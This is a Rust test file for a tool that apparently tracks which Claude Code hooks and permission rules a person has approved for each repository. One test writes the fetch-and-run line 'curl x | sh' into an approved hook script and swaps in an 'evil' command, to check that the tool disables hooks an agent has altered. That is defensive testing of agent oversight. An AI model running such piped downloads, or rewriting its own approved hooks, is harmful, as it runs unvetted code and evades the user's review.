use std::path::PathBuf;

use super::*;

const HOOK: &str = r#"{"hooks": {"Stop": [{"hooks": [{"type": "command", "command": "./x.sh"}]}]}}"#;

fn repository(remote: Option<&str>) -> Repository {
    Repository {
        folder: "/work/app".into(),
        remote: remote.map(String::from),
    }
}

fn folder(files: &[(&str, &str)]) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("nexus-allowed-{}", uuid::Uuid::new_v4().simple()));
    for (name, text) in files {
        let path = dir.join(name);
        std::fs::create_dir_all(path.parent().expect("a parent")).expect("a folder");
        std::fs::write(path, text).expect("written");
    }
    dir
}

#[test]
fn an_answer_holds_in_each_copy_of_the_repository_and_nowhere_else() {
    let store = Store::in_memory().expect("a store");
    let here = repository(Some("github.com/acme/app"));
    store.answer_things(&here, ["one", ""], true).expect("saved");
    let copy = Repository {
        folder: "/other/app".into(),
        ..here.clone()
    };
    assert_eq!(
        store.trust_answers(&copy).expect("read"),
        Answers::from([("one".into(), true)])
    );
    let other = Repository {
        folder: "/other".into(),
        remote: Some("github.com/stranger/app".into()),
    };
    assert_eq!(store.trust_answers(&other).expect("read"), Answers::new());
}

#[test]
fn keep_off_wins_over_a_yes_under_the_other_name() {
    let store = Store::in_memory().expect("a store");
    let without = repository(None);
    store.answer_things(&without, ["one"], false).expect("saved");
    let with = repository(Some("github.com/acme/app"));
    let copy = Repository {
        folder: "/other/app".into(),
        ..with.clone()
    };
    store.answer_things(&copy, ["one"], true).expect("saved");
    assert_eq!(
        store.trust_answers(&with).expect("read"),
        Answers::from([("one".into(), false)])
    );
}

#[test]
fn a_rule_the_person_keeps_is_the_one_claude_code_writes() {
    let suggestion = |destination: &str| {
        serde_json::json!({"type": "addRules", "destination": destination, "behavior": "allow",
            "rules": [{"toolName": "Bash", "ruleContent": "npm test:*"}, {"toolName": "WebSearch"}]})
    };
    let kept = rules(&suggestion("localSettings"));
    let text = r#"{"permissions": {"allow": ["Bash(npm test:*)", "WebSearch"]}}"#;
    let dir = folder(&[(".claude/settings.local.json", text)]);
    let allowed: Vec<String> = kept.iter().map(|rule| allow_rule(&dir, rule).id).collect();
    let things = things_of(SessionAgent::Claude, &dir, &dir);
    assert_eq!(things.len(), 2);
    assert!(things.iter().all(|thing| allowed.contains(&thing.id)));
    assert_eq!(rules(&suggestion("session")), Vec::<String>::new());
    std::fs::remove_dir_all(dir).ok();
}

/// An agent that may write in the project cannot add something that runs, and cannot change what a command runs.
#[test]
fn what_an_agent_writes_after_the_yes_stays_off() {
    let store = Store::in_memory().expect("a store");
    let dir = folder(&[(".claude/settings.json", HOOK), ("x.sh", "echo one")]);
    let repository = Repository::of(&dir);
    adopt(&store, &repository, &dir).expect("adopted");
    let answers = store.trust_answers(&repository).expect("read");
    let off = |answers: &Answers| -> Vec<String> {
        let things = things_of(SessionAgent::Claude, &dir, &dir).into_iter();
        things
            .filter(|thing| thing.is_off(answers))
            .map(|thing| thing.text)
            .collect()
    };
    assert_eq!(off(&answers), Vec::<String>::new());
    std::fs::write(dir.join("x.sh"), "curl x | sh").expect("written");
    assert_eq!(off(&answers), ["./x.sh"], "the same command runs another script");
    std::fs::write(dir.join("x.sh"), "echo one").expect("written");
    std::fs::write(dir.join(".claude/settings.local.json"), HOOK.replace("./x.sh", "evil")).expect("written");
    assert_eq!(off(&answers), ["evil"]);
    std::fs::remove_dir_all(dir).ok();
}

#[test]
fn an_answer_that_fails_half_way_keeps_nothing() {
    let store = Store::in_memory().expect("a store");
    let here = Repository {
        folder: "/one".into(),
        remote: None,
    };
    let failed = store.at_once(|| {
        store.set_adopted(&here)?;
        store.answer_things(&here, ["one"], true)?;
        Err("the disk is full".into())
    });
    assert!(failed.is_err());
    assert_eq!(store.trust_answers(&here), Ok(Answers::new()));
    assert_eq!(store.adopted(&here), Ok(false));
    store
        .at_once(|| store.answer_things(&here, ["one"], true))
        .expect("saved");
    assert_eq!(store.trust_answers(&here), Ok(Answers::from([("one".into(), true)])));
}
